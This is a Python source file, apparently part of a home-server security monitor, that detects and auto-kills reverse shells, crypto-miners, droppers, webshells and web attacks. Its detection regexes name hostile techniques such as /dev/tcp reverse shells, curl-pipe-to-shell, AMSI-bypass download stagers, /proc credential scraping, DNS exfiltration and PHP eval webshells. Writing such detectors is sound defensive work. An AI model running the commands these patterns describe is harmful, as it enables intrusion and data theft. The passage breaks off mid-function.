#!/usr/bin/env python3
"""
Active SOC Security Watcher & Auto-Mitigator for mances-pc.

Lightweight (< 25 MB RAM, Python 3 stdlib only, 100% standalone via cron — zero AI):

7 Detection & Active Defense Modules:
1. Runtime Process & RCE Auto-Kill      : Reverse shell, crypto-miner, /tmp|/dev/shm|memfd binaries,
                                          and web-server (nginx/php) shell spawning.
2. Backdoor / Webshell Auto-Quarantine  : Double extensions (.php.xlsx, .xlsx.php), dangerous exts
                                          (.exe/.bat/.asp/.aspx/.jsp/.ps1/.dll), polyglot magic-byte
                                          mismatch (<?php/MZ/ELF inside .xlsx/.jpg/.pdf), webshell &
                                          Node2Shell signatures (reversible chmod 000 quarantine).
3. Network C2 & Rogue Listening Port    : Outbound C2/reverse-shell sockets from shells/interpreters,
                                          known backdoor ports (4444, 1337, 9001, etc.), and sudden
                                          new unknown listening TCP ports.
4. Web Attack Detector (SQLi/RCE/Probe) : Inspects Nginx/web logs for SQLi, React2Shell/Node2Shell/
                                          PHP RCE, Log4Shell, path traversal, and .env/.git probing.
5. Rogue Docker Container Watcher       : Detects newly spawned unknown containers or privileged/
                                          host-root mounts unexpectedly appearing.
6. Privilege Escalation & Sudo Abuse    : Detects failed sudo, user-not-in-sudoers, su to root,
                                          and useradd/usermod changes in /var/log/auth.log.
7. Persistence Integrity Monitor (FIM)  : SHA-256 baseline on ~/.ssh/authorized_keys, crontab,
                                          ~/.bashrc, ~/.profile, /etc/passwd, /etc/group,
                                          /etc/cron.d, and user systemd units.
"""

from __future__ import annotations

import argparse
import grp
import hashlib
import html
import json
import os
import pwd
import re
import shutil
import signal
import socket
import sys
import time
import urllib.parse
from collections import Counter, defaultdict
from datetime import datetime
from pathlib import Path
from typing import Any

BASE_DIR = Path(__file__).resolve().parent
DEFAULT_ENV_PATH = BASE_DIR / ".env"
STATE_PATH = BASE_DIR / "security-state.json"
QUARANTINE_DIR = BASE_DIR / "quarantine"
DIVIDER = "━━━━━━━━━━━━━━━━━━━━━━"

sys.path.insert(0, str(BASE_DIR))
import monitor  # noqa: E402
import soc_engine  # noqa: E402

_SOC_STORE: soc_engine.SocStore | None = None


def _get_soc_store() -> soc_engine.SocStore | None:
    global _SOC_STORE
    if os.environ.get("SOC_DISABLE_STORE", "").lower() in ("1", "true"):
        return None
    try:
        if _SOC_STORE is None:
            _SOC_STORE = soc_engine.SocStore()
        return _SOC_STORE
    except Exception:
        return None


def _record_storyline_and_decorate(msg: str, dry_run: bool, **kwargs: Any) -> str:
    """Record incident into Guardian SOC SQLite & append Case ID + Web Storyline URL to Telegram alert."""
    if dry_run:
        return msg
    store = _get_soc_store()
    if store is None:
        return msg
    try:
        rec = soc_engine.record_incident(store, **kwargs)
        footer = soc_engine.format_storyline_telegram_footer(rec)
        return f"{msg}\n\n{DIVIDER}\n{footer}"
    except Exception:
        return msg


def get_active_policies(store: soc_engine.SocStore | None = None) -> dict[str, dict[str, list[dict[str, Any]]]]:
    st = store if store is not None else _get_soc_store()
    if st is None:
        return {"BLOCK": {}, "ALLOW": {}}
    try:
        return st.get_policy_index()
    except Exception:
        return {"BLOCK": {}, "ALLOW": {}}


def _safe_exe_sha256(exe_path: str) -> str:
    if not exe_path or not exe_path.startswith("/") or "(deleted)" in exe_path:
        return ""
    p = Path(exe_path)
    if not p.is_file():
        return ""
    try:
        if p.lstat().st_size > 32 * 1024 * 1024:
            return ""
        return sha256_path(p).lower()
    except OSError:
        return ""


def match_process_policy(
    proc: dict[str, Any],
    by_pid: dict[str, dict[str, Any]],
    policies: dict[str, dict[str, list[dict[str, Any]]]],
    store: soc_engine.SocStore | None = None,
) -> tuple[str, dict[str, Any] | None]:
    """
    Evaluate local analyst BLOCK / ALLOW policies for a running process.
    BLOCK ALWAYS takes precedence over ALLOW.
    Returns ("BLOCK", finding_dict) | ("ALLOW", None) | ("NONE", None).
    """
    blk = policies.get("BLOCK") or {}
    alw = policies.get("ALLOW") or {}
    if not blk and not alw:
        return "NONE", None

    args = str(proc.get("args") or "")
    args_low = args.lower()
    exe = str(proc.get("exe") or "").replace(" (deleted)", "").strip()
    need_sha = bool(blk.get("sha256") or alw.get("sha256"))
    exe_sha = _safe_exe_sha256(exe) if need_sha else ""

    # 1. BLOCK rules first (True Positive enforcement -> instant Auto-Kill)
    if exe_sha:
        for rule in blk.get("sha256") or []:
            if rule.get("value") == exe_sha:
                if store:
                    store.bump_policy_hit(int(rule["id"]))
                return "BLOCK", {
                    "category": "ANALYST BLOCKLIST MATCH",
                    "severity": "CRITICAL",
                    "reason": f"Binary cocok dengan SHA-256 Local Blocklist ({exe_sha[:16]}…) — {rule.get('reason') or 'True Positive'}",
                    "auto_kill": True,
                    "proc": proc,
                    "parent": by_pid.get(proc.get("ppid", "")),
                }
    if exe:
        for rule in blk.get("path") or []:
            rv = str(rule.get("value") or "")
            if rv and (exe == rv or exe.startswith(rv + "/")):
                if store:
                    store.bump_policy_hit(int(rule["id"]))
                return "BLOCK", {
                    "category": "ANALYST BLOCKLIST MATCH",
                    "severity": "CRITICAL",
                    "reason": f"Binary path cocok dengan Local Blocklist ({rv}) — {rule.get('reason') or 'True Positive'}",
                    "auto_kill": True,
                    "proc": proc,
                    "parent": by_pid.get(proc.get("ppid", "")),
                }
    for rule in blk.get("cmdline") or []:
        rv = str(rule.get("value") or "").lower()
        if rv and rv in args_low:
            if store:
                store.bump_policy_hit(int(rule["id"]))
            return "BLOCK", {
                "category": "ANALYST BLOCKLIST MATCH",
                "severity": "CRITICAL",
                "reason": f"Command cocok dengan Local Blocklist ({rule.get('value', '')[:60]}) — {rule.get('reason') or 'True Positive'}",
                "auto_kill": True,
                "proc": proc,
                "parent": by_pid.get(proc.get("ppid", "")),
            }

    # 2. ALLOW rules (False Positive exclusions)
    if exe_sha:
        for rule in alw.get("sha256") or []:
            if rule.get("value") == exe_sha:
                if store:
                    store.bump_policy_hit(int(rule["id"]))
                return "ALLOW", None
    if exe:
        for rule in alw.get("path") or []:
            rv = str(rule.get("value") or "")
            if rv and (exe == rv or exe.startswith(rv + "/")):
                if store:
                    store.bump_policy_hit(int(rule["id"]))
                return "ALLOW", None
    for rule in alw.get("cmdline") or []:
        rv = str(rule.get("value") or "").lower()
        if rv and rv in args_low:
            if store:
                store.bump_policy_hit(int(rule["id"]))
            return "ALLOW", None

    return "NONE", None


def match_file_policy(
    fpath: Path,
    file_sha: str,
    policies: dict[str, dict[str, list[dict[str, Any]]]],
    store: soc_engine.SocStore | None = None,
) -> tuple[str, str]:
    """
    Evaluate local analyst BLOCK / ALLOW policies for a file.
    BLOCK ALWAYS takes precedence over ALLOW.
    Returns ("BLOCK", reason) | ("ALLOW", reason) | ("NONE", "").
    """
    blk = policies.get("BLOCK") or {}
    alw = policies.get("ALLOW") or {}
    p_str = str(fpath)
    sha_low = (file_sha or "").lower()

    if sha_low and len(sha_low) == 64:
        for rule in blk.get("sha256") or []:
            if rule.get("value") == sha_low:
                if store:
                    store.bump_policy_hit(int(rule["id"]))
                return "BLOCK", f"File cocok dengan SHA-256 Local Blocklist ({sha_low[:16]}…) — {rule.get('reason') or 'True Positive'}"
    for rule in blk.get("path") or []:
        rv = str(rule.get("value") or "")
        if rv and (p_str == rv or p_str.startswith(rv + "/")):
            if store:
                store.bump_policy_hit(int(rule["id"]))
            return "BLOCK", f"Path file cocok dengan Local Blocklist ({rv}) — {rule.get('reason') or 'True Positive'}"

    if sha_low and len(sha_low) == 64:
        for rule in alw.get("sha256") or []:
            if rule.get("value") == sha_low:
                if store:
                    store.bump_policy_hit(int(rule["id"]))
                return "ALLOW", str(rule.get("reason") or "SHA-256 exclusion")
    for rule in alw.get("path") or []:
        rv = str(rule.get("value") or "")
        if rv and (p_str == rv or p_str.startswith(rv + "/")):
            if store:
                store.bump_policy_hit(int(rule["id"]))
            return "ALLOW", str(rule.get("reason") or "Path exclusion")

    return "NONE", ""

# ==============================================================================
# Detection Signatures & Rules
# ==============================================================================

MINER_PATTERNS = [
    re.compile(r"\b(xmrig|kdevtmpfsi|kinsing|minerd|cpuminer|ethminer|t-rex|nbminer)\b", re.IGNORECASE),
    re.compile(r"stratum\+(tcp|ssl)://", re.IGNORECASE),
    re.compile(r"(moneroocean|hashvault|supportxmr|nanopool)", re.IGNORECASE),
]

REVSHELL_PATTERNS = [
    re.compile(r"/dev/(tcp|udp)/\d{1,3}(?:\.\d{1,3}){3}/\d+"),
    re.compile(r"\b(?:ba)?sh\s+-i\s+>&\s*/dev/"),
    re.compile(r"\bnc(?:at)?\b.*\s+-e\s+/(?:bin|usr/bin)/(?:ba)?sh"),
    re.compile(r"mkfifo\s+/tmp/\S+.*(?:nc|ncat|telnet)\b"),
    re.compile(r"python[23]?\s+-c\s+.*(?:pty\.spawn|socket\.socket).*connect", re.IGNORECASE),
    re.compile(r"socat\b.*exec:(?:/bin/)?(?:ba)?sh", re.IGNORECASE),
    re.compile(r"perl\s+-e\s+.*socket.*exec", re.IGNORECASE),
    re.compile(r"(?:mkfifo|/bin/(?:ba)?sh)[^\n]{0,120}openssl\s+s_client[^\n]{0,80}-connect\s+\S+:\d+|openssl\s+s_client[^\n]{0,120}-connect\s+\S+:\d+[^\n]{0,120}(?:\||/bin/(?:ba)?sh|mkfifo)", re.IGNORECASE),
]

# Anti-Tamper / Self-Defense: detects malware trying to kill/wipe Guardian SOC or security crons
ANTI_TAMPER_PATTERNS = [
    re.compile(r"\b(?:pkill|killall)\b[^\n]{0,120}(?:security_watcher|soc_web|soc_daemon|guardian-soc|fail2ban)", re.IGNORECASE),
    re.compile(r"\bsystemctl\b[^\n]{0,80}\b(?:stop|disable|mask)\b[^\n]{0,80}(?:guardian-soc|auditd|fail2ban)", re.IGNORECASE),
    re.compile(r"\brm\s+-[a-zA-Z]*r[a-zA-Z]*f[a-zA-Z]*\b[^\n]{0,120}server-guardian-monitor", re.IGNORECASE),
    re.compile(r"\bcrontab\s+-r\b", re.IGNORECASE),
    re.compile(r"\bchattr\s+-i\b[^\n]{0,120}server-guardian-monitor", re.IGNORECASE),
    re.compile(r"\b(?:ufw\s+disable|iptables\s+-F)\b", re.IGNORECASE),
    re.compile(r"(?:>\s*|truncate\s+-s\s*0\s+)/var/log/(?:auth\.log|syslog|audit/audit\.log)", re.IGNORECASE),
]

DROPPER_PATTERNS = [
    # Linux curl/wget pipe-to-shell, process substitution, memfd fileless, or download-and-exec stagers
    re.compile(r"\b(?:curl|wget)\b[^\n]{0,220}\|\s*(?:sudo\s+)?(?:ba|da|z)?sh\b", re.IGNORECASE),
    re.compile(r"\b(?:(?:ba|z)?sh|source)\s+<\s*\(\s*(?:curl|wget)\b[^\n]{0,200}https?://", re.IGNORECASE),
    re.compile(r"\beval\s+\"\$\(\s*(?:curl|wget)\b[^\n]{0,200}https?://", re.IGNORECASE),
    re.compile(r"(?:memfd_create|/proc/self/fd/\d+)[^\n]{0,120}(?:exec|python|perl|sh)|/\?{2,4}/[a-z\?\*]{2,8}\s+/\?{2,4}/", re.IGNORECASE),
    re.compile(r"\b(?:chisel\s+client|frpc\s+-c)\b", re.IGNORECASE),
    re.compile(r"\b(?:curl|wget)\b[^\n]{0,220}(?:-o|-O)\s*/(?:tmp|dev/shm|var/tmp)/\S+[^\n]{0,120}(?:chmod\s+\+x|&&|\|\||;)", re.IGNORECASE),
    re.compile(r"\bbase64\s+(?:-d|--decode)\b[^\n]{0,120}\|\s*(?:ba|da|z)?sh\b", re.IGNORECASE),
    re.compile(r"\b(?:xxd\s+-r(?:\s+-p)?|rev)\b[^\n]{0,120}\|\s*(?:base64\s+(?:-d|--decode)\s*\|\s*)?(?:ba|da|z)?sh\b", re.IGNORECASE),
    re.compile(r"\bpython[23]?\s+-c\s+[^\n]{0,260}(?:urllib|requests|http\.client)[^\n]{0,160}(?:exec|eval|system|popen)", re.IGNORECASE),
    re.compile(r"\bphp\s+-r\s+[^\n]{0,260}(?:file_get_contents|curl_exec)[^\n]{0,160}(?:eval|system|exec)", re.IGNORECASE),
    # PowerShell / Windows-style obfuscated download-and-execute & AMSI bypass stagers
    re.compile(r"\b(?:powershell|pwsh)\b[^\n]{0,300}(?:WebClient|DownloadFile|DownloadString|DownloadData|AmsiUtils|amsiInitFailed|Invoke-Expression|\bIEX\b|-EncodedCommand|-enc\b)", re.IGNORECASE),
    re.compile(r"(?:System\.Net\.WebClient|AmsiUtils|amsiInitFailed)", re.IGNORECASE),
    re.compile(r"(?:DownloadFile|DownloadString|DownloadData)\s*[\(\"'@]?", re.IGNORECASE),
    # Process memory dump & /proc secret scraping (post-RCE credential harvesting)
    re.compile(r"\b(?:gcore|gdb\b[^\n]{0,80}(?:-p|--pid)|procdump)\b", re.IGNORECASE),
    re.compile(r"/proc/(?:\d+|\*)/mem\b", re.IGNORECASE),
    re.compile(r"\b(?:cat|strings|grep|tr|dd)\b[^\n]{0,120}/proc/(?:\d+|\*)/environ\b", re.IGNORECASE),
]

DNS_EXFIL_PATTERNS = [
    # nslookup <exfil-subdomain> <attacker-ip>  OR  dig @<attacker-ip> <exfil-subdomain>
    re.compile(r"(?:^|[;&|\s])nslookup\s+[^\n]{1,180}\s+(?P<dns_ip>\d{1,3}(?:\.\d{1,3}){3})\b", re.IGNORECASE),
    re.compile(r"(?:^|[;&|\s])dig\s+[^\n]{0,120}@(?P<dns_ip>\d{1,3}(?:\.\d{1,3}){3})\b", re.IGNORECASE),
    # `host <domain> <attacker-ip>` only as an actual command (never CLI flags like `--host 0.0.0.0`)
    re.compile(r"(?:^|[;&|]\s*)host\s+[a-zA-Z0-9._-]+\.[a-zA-Z]{2,}\s+(?P<dns_ip>\d{1,3}(?:\.\d{1,3}){3})\b", re.IGNORECASE),
]

SAFE_DNS_RESOLVERS = {
    "0.0.0.0",
    "127.0.0.1",
    "127.0.0.53",
    "127.0.0.54",
    "1.1.1.1",
    "1.0.0.1",
    "8.8.8.8",
    "8.8.4.4",
    "9.9.9.9",
    "149.112.112.112",
    "100.100.100.100",
}


def deobfuscate_command(text: str) -> str:
    """
    Multi-layer de-obfuscator shared with Guardian SOC DFIR engine:
    Handles double URL-decode, string concat (+ / .), $IFS, backtick, caret, backslash-split,
    Hex (\\xHH / xxd / fromhex), Octal ($'\\ooo'), Unicode (\\uXXXX), chr()/fromCharCode/[char],
    PS -f format, ROT13, rev/strrev, and recursive Base64 + Gzip/Zlib decompression!
    """
    deobf, decoded_blocks, _, _ = soc_engine.deobfuscate_payload(text)
    if decoded_blocks:
        extra = " ".join(b.get("decoded", "") for b in decoded_blocks)
        return f"{deobf} {extra}"
    return deobf


WEB_PARENT_COMMS = {
    "nginx",
    "php-fpm",
    "php-fpm7.4",
    "php-fpm8.2",
    "php-fpm8.3",
    "php-fpm8.4",
    "php",
    "apache2",
    "httpd",
    "caddy",
}
SUSPICIOUS_WEB_CHILDREN = {
    "sh",
    "bash",
    "dash",
    "nc",
    "ncat",
    "netcat",
    "socat",
    "curl",
    "wget",
    "perl",
    "python",
    "python3",
}

STRICT_SHELL_OUTBOUND_COMMS = {"sh", "bash", "dash", "nc", "ncat", "netcat", "socat"}
INTERPRETER_OUTBOUND_COMMS = {"php", "php-fpm"}
SHELL_OUTBOUND_COMMS = STRICT_SHELL_OUTBOUND_COMMS | INTERPRETER_OUTBOUND_COMMS
PHP_SAFE_OUTBOUND_PORTS = {80, 443, 8728, 8729, 3306, 5432, 6379}
PHP_LEGIT_CLI_RE = re.compile(r"(?:\bcomposer(?:\.phar)?\b|\bartisan\b|\bphpunit\b|\bpest\b|vendor/bin/)", re.IGNORECASE)
PHP_SUSPICIOUS_CMD_RE = re.compile(
    r"(?:(?:^|\s)-r\b|fsockopen|stream_socket_client|base64_decode|eval\s*\(|/tmp/|/dev/shm/|/var/tmp/|shell_exec|passthru|proc_open)",
    re.IGNORECASE,
)
KNOWN_C2_PORTS = {4444, 4445, 1337, 31337, 5555, 6666, 6667, 6697, 12345, 54321}

SECRET_REDACT_PATTERNS: list[tuple[re.Pattern[str], str]] = [
    (re.compile(r"(?i)((?:--?(?:pass(?:word)?|token|secret|api[-_]?key)|(?:PASS(?:WORD)?|TOKEN|SECRET|API_KEY|AUTH)=)[\s=]*)([^\s'\"&;]+)"), r"\1[REDACTED]"),
    (re.compile(r"(?i)(Bearer\s+)([A-Za-z0-9._~+/=-]{8,})"), r"\1[REDACTED]"),
    (re.compile(r"\b(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9]{16,}\b"), "[REDACTED_GH_TOKEN]"),
    (re.compile(r"\bgithub_pat_[A-Za-z0-9_]{20,}\b"), "[REDACTED_GH_PAT]"),
    (re.compile(r"\bdckr_pat_[A-Za-z0-9_-]{16,}\b"), "[REDACTED_DOCKER_PAT]"),
    (re.compile(r"\b\d{8,12}:[A-Za-z0-9_-]{30,}\b"), "[REDACTED_TG_TOKEN]"),
]

SAFE_TMP_EXE_KEYWORDS = (
    "remotion",
    "chromium",
    "chrome",
    "electron",
    "blender",
    "puppeteer",
    "9remote",
    "appimage",
    ".mount_",
    "antigravity",
    "agy",
    "vscode",
    "pyinstaller",
    "_mei",
)

DANGEROUS_EXTENSIONS = {
    ".exe",
    ".bat",
    ".cmd",
    ".com",
    ".scr",
    ".vbs",
    ".vbe",
    ".ps1",
    ".psm1",
    ".dll",
    ".asp",
    ".aspx",
    ".ashx",
    ".asmx",
    ".jsp",
    ".jspx",
    ".phtml",
    ".phar",
    ".php3",
    ".php4",
    ".php5",
    ".php7",
}

DOUBLE_EXT_RE = re.compile(
    r"(?:\.(?:php\d?|phtml|phar|aspx?|jspx?|exe|bat|cmd|ps1)\.[a-z0-9]{1,8}$|"
    r"\.(?:xlsx?|docx?|pdf|jpe?g|png|gif|webp|csv|txt)\.(?:php\d?|phtml|phar|aspx?|jsp|sh|exe|bat)$)",
    re.IGNORECASE,
)

POLYGLOT_CHECK_EXTS = {
    ".xlsx",
    ".xls",
    ".docx",
    ".doc",
    ".pdf",
    ".jpg",
    ".jpeg",
    ".png",
    ".gif",
    ".webp",
    ".csv",
    ".txt",
}

WEBSHELL_CONTENT_PATTERNS: list[tuple[str, re.Pattern[bytes]]] = [
    (
        "PHP obfuscated eval/decode webshell",
        re.compile(
            rb"eval\s*\(\s*(?:@?\s*)?(?:base64_decode|gzinflate|gzuncompress|str_rot13|\$_(?:GET|POST|REQUEST|COOKIE))",
            re.IGNORECASE,
        ),
    ),
    (
        "PHP command execution from HTTP input",
        re.compile(
            rb"(?:system|shell_exec|passthru|exec|proc_open|popen)\s*\(\s*\$_(?:GET|POST|REQUEST|COOKIE)",
            re.IGNORECASE,
        ),
    ),
    (
        "PHP assert() webshell",
        re.compile(rb"assert\s*\(\s*\$_(?:GET|POST|REQUEST|COOKIE)", re.IGNORECASE),
    ),
    (
        "PHP file_put_contents dropper from HTTP input",
        re.compile(rb"file_put_contents\s*\([^;\n]{0,120}\$_(?:GET|POST|REQUEST)", re.IGNORECASE),
    ),
    (
        "Node.js RCE / child_process from HTTP req",
        re.compile(rb"child_process[^\n]{0,80}exec(?:Sync)?\s*\([^\n]{0,80}req\.(?:query|body|params)", re.IGNORECASE),
    ),
    (
        "Crypto-miner stratum config",
        re.compile(rb"stratum\+(?:tcp|ssl)://|xmrig", re.IGNORECASE),
    ),
]

WEB_ATTACK_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    (
        "SQL Injection",
        re.compile(
            r"(?:union(?:\+|%20|\s)+select|information_schema|sleep\(\d+\)|benchmark\(|waitfor(?:\+|%20)delay|(?:'|%27)(?:\+|%20)?or(?:\+|%20)?(?:'|%27)?1(?:'|%27)?=(?:'|%27)?1)",
            re.IGNORECASE,
        ),
    ),
    (
        "RCE / React2Shell / Node2Shell / Stager",
        re.compile(
            r"(?:\$\{jndi:|__proto__|constructor\.prototype|child_process|shell_exec|base64_decode|/bin/(?:ba)?sh|cmd\.exe|powershell|pwsh|AmsiUtils|WebClient|DownloadFile|DownloadString|DownloadData|Add-Type|certutil|wget(?:\+|%20|\s)+http|curl(?:\+|%20|\s)+http|nslookup(?:\+|%20|\s)+|/actuator/heapdump|/debug/pprof/heap|next-action.*constructor)",
            re.IGNORECASE,
        ),
    ),
    (
        "Path Traversal / LFI",
        re.compile(r"(?:\.\./|\.\.%2f|%2e%2e%2f|/etc/passwd|/etc/shadow|/proc/self/environ)", re.IGNORECASE),
    ),
    (
        "Secret / Admin Probing",
        re.compile(r"(?:/\.env\b|/\.git/config|/wp-login\.php|/xmlrpc\.php|/phpmyadmin|/vendor/phpunit)", re.IGNORECASE),
    ),
]

PRIVESC_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    ("USER NOT IN SUDOERS", re.compile(r"sudo:\s+(?P<user>\S+)\s+:\s+user NOT in sudoers.*COMMAND=(?P<cmd>.*)")),
    ("SUDO AUTH GAGAL", re.compile(r"sudo:\s+(?P<user>\S+)\s+:\s+(?:\d+\s+)?incorrect password attempts?.*COMMAND=(?P<cmd>.*)")),
    ("USER BARU DIBUAT", re.compile(r"useradd\[\d+\]:\s+new user:\s+name=(?P<user>[^,\s]+)")),
    ("AKSES GRUP SUDO DIUBAH", re.compile(r"usermod\[\d+\]:\s+add '(?P<user>[^']+)' to group '(?:sudo|wheel|docker|root)'")),
    ("SU KE ROOT GAGAL", re.compile(r"su\[\d+\]:\s+FAILED SU \(to root\)\s+(?P<user>\S+)")),
]

SKIP_DIR_NAMES = {
    "node_modules",
    ".git",
    "vendor",
    "quarantine",
    "__pycache__",
    ".ICE-unix",
    ".X11-unix",
    ".XIM-unix",
    ".font-unix",
    "snap.discord",
    "node-compile-cache",
    ".cache",
}
SKIP_DIR_PREFIXES = (
    "remotion-",
    "puppeteer_",
    "react-motion-",
    "blender_",
    "hsperfdata_",
    "snap-private-tmp",
    "systemd-private-",
    "mances-tg-backup-",
    "android-",
)

TEXT_SCAN_EXTS = {
    ".php",
    ".phtml",
    ".phar",
    ".inc",
    ".js",
    ".cjs",
    ".mjs",
    ".sh",
    ".py",
    ".pl",
    ".cgi",
    ".asp",
    ".aspx",
    ".jsp",
}

NGINX_LOG_RE = re.compile(
    r'^(?P<ip>[0-9a-fA-F:.]+)\s+\S+\s+\S+\s+\[[^\]]+\]\s+"(?P<method>[A-Z]+)\s+(?P<uri>\S+)\s+HTTP/[^"]+"\s+(?P<status>\d{3})(?:\s+\S+\s+"[^"]*"\s+"(?P<ua>[^"]*)")?'
)


def get_sec_config() -> dict[str, Any]:
    base_cfg = monitor.get_config()
    watch_dirs_raw = os.environ.get(
        "SECURITY_WATCH_DIRS",
        "/var/www,/tmp,/dev/shm,/var/tmp",
    )
    watch_dirs = [Path(p.strip()) for p in watch_dirs_raw.split(",") if p.strip()]
    web_containers_raw = os.environ.get("SECURITY_WEB_CONTAINERS", "nginx")
    web_containers = [c.strip() for c in web_containers_raw.split(",") if c.strip()]
    base_cfg.update(
        {
            "auto_mitigate": os.environ.get("SECURITY_AUTO_MITIGATE", "true").strip().lower()
            in ("1", "true", "yes", "on"),
            "watch_dirs": watch_dirs,
            "web_containers": web_containers,
            "sec_state_path": Path(os.environ.get("SECURITY_STATE_FILE", str(STATE_PATH))),
            "quarantine_dir": Path(os.environ.get("SECURITY_QUARANTINE_DIR", str(QUARANTINE_DIR))),
            "max_file_scan_bytes": int(os.environ.get("SECURITY_MAX_FILE_BYTES", str(5 * 1024 * 1024))),
        }
    )
    return base_cfg


def load_sec_state(path: Path) -> dict[str, Any]:
    default: dict[str, Any] = {
        "initialized": False,
        "known_files": {},
        "fim_hashes": {},
        "known_containers": {},
        "container_meta": {},
        "alerted_containers": {},
        "known_listen_ports": [],
        "auth_privesc_inode": None,
        "auth_privesc_offset": 0,
        "alerted_pids": {},
        "alerted_files": {},
        "alerted_net": {},
        "alerted_web": {},
        "pending_alerts": [],
    }
    if not path.is_file():
        return default
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
        for k, v in default.items():
            data.setdefault(k, v)
        return data
    except Exception:
        return default


def save_sec_state(path: Path, state: dict[str, Any]) -> None:
    tmp = path.with_suffix(".tmp")
    tmp.write_text(json.dumps(state, indent=2), encoding="utf-8")
    os.chmod(tmp, 0o600)
    tmp.replace(path)


def sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def sha256_path(path: Path) -> str:
    h = hashlib.sha256()
    with open(path, "rb") as fh:
        for chunk in iter(lambda: fh.read(65536), b""):
            h.update(chunk)
    return h.hexdigest()


def fmt_size(size_b: int) -> str:
    if size_b >= 1024**2:
        return f"{size_b / (1024**2):.1f} MB"
    if size_b >= 1024:
        return f"{size_b / 1024:.1f} KB"
    return f"{size_b} B"


def soc_header(icon: str, badge: str, title: str, hostname: str, simulated: bool = False) -> list[str]:
    sim_tag = "[SIMULASI] " if simulated else ""
    return [
        f"{icon} <b>{sim_tag}{html.escape(title)}</b>",
        f"<code>[{html.escape(badge)}]</code>  🖥️ <code>{html.escape(hostname)}</code>",
        f"⏰ {html.escape(monitor.now_short_str())}",
        DIVIDER,
    ]


def redact_sensitive_cmdline(cmd: str) -> str:
    """Mask inline tokens/passwords in command lines before sending alerts."""
    if not cmd:
        return "-"
    out = cmd
    for pat, repl in SECRET_REDACT_PATTERNS:
        out = pat.sub(repl, out)
    return out


def format_duration_short(seconds: float) -> str:
    sec = max(0, int(seconds))
    if sec < 60:
        return f"{sec} dtk"
    mins, rem = divmod(sec, 60)
    if mins < 60:
        return f"{mins} mnt {rem} dtk"
    hrs, rem_m = divmod(mins, 60)
    if hrs < 24:
        return f"{hrs} jam {rem_m} mnt"
    days, rem_h = divmod(hrs, 24)
    return f"{days} hari {rem_h} jam"


def reverse_dns_hint(ip: str) -> str:
    """Fast, safe reverse DNS or known cloud hint (never blocks long)."""
    if not ip or ip in ("-", "0.0.0.0", "::"):
        return ""
    if ip.startswith("20.205.243.") or ip.startswith("140.82."):
        return "GitHub/MSFT"
    old_timeout = socket.getdefaulttimeout()
    try:
        socket.setdefaulttimeout(1.2)
        host, _, _ = socket.gethostbyaddr(ip)
        if host and host != ip:
            return host
    except Exception:
        pass
    finally:
        socket.setdefaulttimeout(old_timeout)
    return ""


def get_container_details(container_name: str) -> dict[str, Any]:
    """Extract Docker container IP, network, command, mounts, and --rm mode via docker inspect."""
    details: dict[str, Any] = {
        "name": container_name,
        "image": "-",
        "ip": "-",
        "network": "-",
        "cmd": "-",
        "mounts": [],
        "auto_remove": False,
        "privileged": False,
        "started_at": "",
    }
    if not container_name:
        return details
    out = monitor._run_cmd(["docker", "inspect", container_name], timeout=6)
    if not out:
        return details
    try:
        info = json.loads(out)[0]
    except Exception:
        return details

    cfg_obj = info.get("Config", {}) or {}
    hc = info.get("HostConfig", {}) or {}
    ns = info.get("NetworkSettings", {}) or {}
    st_obj = info.get("State", {}) or {}

    details["image"] = cfg_obj.get("Image") or "-"
    details["auto_remove"] = bool(hc.get("AutoRemove", False))
    details["privileged"] = bool(hc.get("Privileged", False))
    details["started_at"] = str(st_obj.get("StartedAt") or "")

    ep = cfg_obj.get("Entrypoint") or []
    cm = cfg_obj.get("Cmd") or []
    parts: list[str] = []
    if isinstance(ep, list):
        parts.extend(str(x) for x in ep)
    elif ep:
        parts.append(str(ep))
    if isinstance(cm, list):
        parts.extend(str(x) for x in cm)
    elif cm:
        parts.append(str(cm))
    if parts:
        details["cmd"] = redact_sensitive_cmdline(" ".join(parts).strip())

    net_mode = str(hc.get("NetworkMode") or "")
    networks = ns.get("Networks") or {}
    ips: list[str] = []
    net_names: list[str] = []
    for nname, ndata in networks.items():
        net_names.append(nname)
        ip_addr = (ndata or {}).get("IPAddress") or ""
        if ip_addr:
            ips.append(ip_addr)
    if ips:
        details["ip"] = ips[0]
    elif net_mode == "host":
        details["ip"] = "host-net"
    elif ns.get("IPAddress"):
        details["ip"] = str(ns.get("IPAddress"))
    details["network"] = ", ".join(net_names[:2]) if net_names else (net_mode or "-")

    mounts: list[str] = []
    for m in info.get("Mounts") or []:
        src = m.get("Source", "")
        dst = m.get("Destination", "")
        if src and dst:
            mounts.append(f"{src}:{dst}")
    details["mounts"] = mounts[:4]
    return details


def get_pid_sockets(pid_str: str) -> list[str]:
    """Return active TCP sockets (local -> remote) belonging to a specific PID."""
    if not pid_str or not pid_str.isdigit():
        return []
    out = monitor._run_cmd(["ss", "-tnpH", "state", "established"], timeout=5)
    hits: list[str] = []
    needle = f"pid={pid_str},"
    needle_end = f"pid={pid_str})"
    for line in out.splitlines():
        if needle not in line and needle_end not in line:
            continue
        parts = line.split(None, 4)
        if len(parts) >= 4:
            hits.append(f"{parts[2]} -> {parts[3]}")
            if len(hits) >= 3:
                break
    return hits


def collect_pid_forensics(pid_str: str) -> dict[str, Any]:
    """Collect rich process, container, IP, and command-line forensics BEFORE killing a PID."""
    info: dict[str, Any] = {
        "pid": pid_str,
        "ppid": "-",
        "user": "-",
        "comm": "-",
        "cmdline": "-",
        "exe": "-",
        "cwd": "-",
        "parent_comm": "-",
        "parent_cmdline": "-",
        "container_name": "",
        "container_ip": "",
        "container_image": "",
        "sockets": [],
    }
    if not pid_str or not pid_str.isdigit():
        return info

    proc_dir = Path(f"/proc/{pid_str}")
    try:
        raw_cmd = (proc_dir / "cmdline").read_bytes()
        cmd = " ".join(part.decode("utf-8", errors="replace") for part in raw_cmd.split(b"\x00") if part).strip()
        if cmd:
            info["cmdline"] = redact_sensitive_cmdline(cmd)
    except OSError:
        pass

    try:
        info["comm"] = (proc_dir / "comm").read_text(encoding="utf-8", errors="replace").strip() or "-"
    except OSError:
        pass

    try:
        info["exe"] = os.readlink(proc_dir / "exe")
    except OSError:
        pass

    try:
        info["cwd"] = os.readlink(proc_dir / "cwd")
    except OSError:
        pass

    try:
        status_txt = (proc_dir / "status").read_text(encoding="utf-8", errors="replace")
